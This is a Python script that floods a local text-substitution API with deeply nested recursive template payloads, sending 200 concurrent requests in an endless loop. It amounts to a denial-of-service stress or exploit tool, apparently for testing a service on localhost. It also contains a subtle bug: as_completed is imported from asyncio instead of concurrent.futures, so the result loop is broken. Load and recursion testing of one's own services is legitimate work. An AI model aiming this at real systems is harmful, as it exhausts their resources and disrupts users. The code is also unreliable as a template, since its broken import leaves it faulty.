from asyncio import as_completed

import requests, json
from concurrent.futures import ThreadPoolExecutor

def send_request(
    headers: dict[str, str],
    data: dict[str, str]
) -> str:
    response = requests.post(
        url="http://localhost:9877/api/text/substitute",
        headers=headers,
        data=json.dumps(data)
    )
    msg = f"Response status is {response.status_code}\n"
    try:
        length = int(response.headers.get("Content-Length"))
        msg += f"Response length is {length}\n"
        if length > 0:
            msg += "response body:\n"
            msg += response.content.decode() + '\n'
        else:
            msg += "There is no response body\n"
    except TypeError:
        msg += "There is no response body\n"
    return msg

if __name__ == '__main__':
    try:
        headers = {
            'Content-Type': 'application/json'
        }
        data = {
            "template": '${arg0}',
            "substitutions": {}
        }
        depth = int(input("Enter recursion depth: "))
        for i in range(0, depth):
            data["substitutions"][f"arg{i}"] = ''
            for j in range(0, 1):
                data['substitutions'][f"arg{i}"] += f'${{arg{i + 1}}}'
        max_requests = 200
        with ThreadPoolExecutor(max_requests) as executor:
            while True:
                futures = [executor.submit(send_request, headers, data) for _ in range(0, max_requests)]
                for future in as_completed(futures):
                    print(future.result())
    except KeyboardInterrupt:
        print("\nEnding the program")